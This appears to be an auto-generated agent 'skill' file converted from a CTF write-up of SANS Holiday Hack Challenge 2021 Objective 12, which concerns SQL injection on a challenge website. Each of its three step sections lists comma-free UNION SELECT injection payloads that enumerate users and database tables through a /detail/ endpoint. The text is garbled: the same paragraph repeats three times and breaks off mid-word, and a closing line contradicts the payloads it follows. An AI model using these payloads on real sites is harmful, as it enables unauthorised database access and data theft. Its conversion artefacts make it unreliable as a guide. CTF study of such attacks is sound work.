---
id: challenge-objective-12-frost-tower-website-checkup-64dde9
name: OBJECTIVE 12 - Frost Tower Website Checkup
description: Investigate Frost Tower's website for security issues. This source code will be useful in your analysis. In Jack Frost's TODO list, what job position does Jack plan to offer Santa? Ribb Bonbowford, in Santa's dining room, may have some pointers for you.
category: web
triggers: [objective 12 - frost tower website checkup, sql_injection, sans holiday hack challenge 2021, objective, frost, tower, website, checkup]
tools: []
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: beta-j-sans-holiday-hack-challenge-2021-1951388de052
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# OBJECTIVE 12 - Frost Tower Website Checkup

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `beta-j-sans-holiday-hack-challenge-2021-1951388de052.json` (`TECH-824730FE84F97A64`)
**Source validation:** `imported`

## When to use

- OBJECTIVE 12 - Frost Tower Website Checkup
- sql_injection
- SANS Holiday Hack Challenge 2021

## Steps

### 1. 3. SQL Injection

Now that I had access to the Dashboard, I was able to view details and edit some fields for the users that registered on the *‘Contact Us’* pages. I decided to start looking for a possible SQLi entry point. I did this by searching the code for every instance where there is a SELECT * FROM statement in the code as this could be a potential SQLi entry point. All the website parts I have access to appear to pass on sanitised user input to the SELCT * FROM operation by using the escape()[^1] functio Documented artifact: .../detail/1,2 OR 1=1

**Expected:** .../detail/1,2 UNION SELECT * FROM (SELECT 11)A JOIN (SELECT 22)B JOIN (SELECT 33)C JOIN (SELECT 44)D JOIN (SELECT 55)E JOIN (SELECT 66)F JOIN (SELECT 77)G;-- ... .../detail/1,2 UNION SELECT * FROM ((SELECT 11)A JOIN (SELECT name FROM users)B JOIN (SELECT 33)C JOIN (SELECT 44)D JOIN (SELECT 55)E JOIN (SELECT 66)F JOIN (SELECT 77)G);-- ... .../detail/1,2 UNION SELECT * FROM ((SELECT 11)A JOIN (SELECT table_name FROM information_schema.tables)B JOIN (SELECT 33)C JOIN (SELECT 44)D JOIN (SELECT 55)E

### 2. 3. SQL Injection (command 2)

Now that I had access to the Dashboard, I was able to view details and edit some fields for the users that registered on the *‘Contact Us’* pages. I decided to start looking for a possible SQLi entry point. I did this by searching the code for every instance where there is a SELECT * FROM statement in the code as this could be a potential SQLi entry point. All the website parts I have access to appear to pass on sanitised user input to the SELCT * FROM operation by using the escape()[^1] functio Documented artifact: …/detail/1,2 OR 1=1 ORDER by email

**Expected:** .../detail/1,2 UNION SELECT * FROM (SELECT 11)A JOIN (SELECT 22)B JOIN (SELECT 33)C JOIN (SELECT 44)D JOIN (SELECT 55)E JOIN (SELECT 66)F JOIN (SELECT 77)G;-- ... .../detail/1,2 UNION SELECT * FROM ((SELECT 11)A JOIN (SELECT name FROM users)B JOIN (SELECT 33)C JOIN (SELECT 44)D JOIN (SELECT 55)E JOIN (SELECT 66)F JOIN (SELECT 77)G);-- ... .../detail/1,2 UNION SELECT * FROM ((SELECT 11)A JOIN (SELECT table_name FROM information_schema.tables)B JOIN (SELECT 33)C JOIN (SELECT 44)D JOIN (SELECT 55)E

### 3. 3. SQL Injection (command 3)

Now that I had access to the Dashboard, I was able to view details and edit some fields for the users that registered on the *‘Contact Us’* pages. I decided to start looking for a possible SQLi entry point. I did this by searching the code for every instance where there is a SELECT * FROM statement in the code as this could be a potential SQLi entry point. All the website parts I have access to appear to pass on sanitised user input to the SELCT * FROM operation by using the escape()[^1] functio Documented artifact: .../detail/1,2 UNION SELECT * FROM users WHERE user_status=1 OR user_status=2

**Expected:** .../detail/1,2 UNION SELECT * FROM (SELECT 11)A JOIN (SELECT 22)B JOIN (SELECT 33)C JOIN (SELECT 44)D JOIN (SELECT 55)E JOIN (SELECT 66)F JOIN (SELECT 77)G;-- ... .../detail/1,2 UNION SELECT * FROM ((SELECT 11)A JOIN (SELECT name FROM users)B JOIN (SELECT 33)C JOIN (SELECT 44)D JOIN (SELECT 55)E JOIN (SELECT 66)F JOIN (SELECT 77)G);-- ... .../detail/1,2 UNION SELECT * FROM ((SELECT 11)A JOIN (SELECT table_name FROM information_schema.tables)B JOIN (SELECT 33)C JOIN (SELECT 44)D JOIN (SELECT 55)E

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
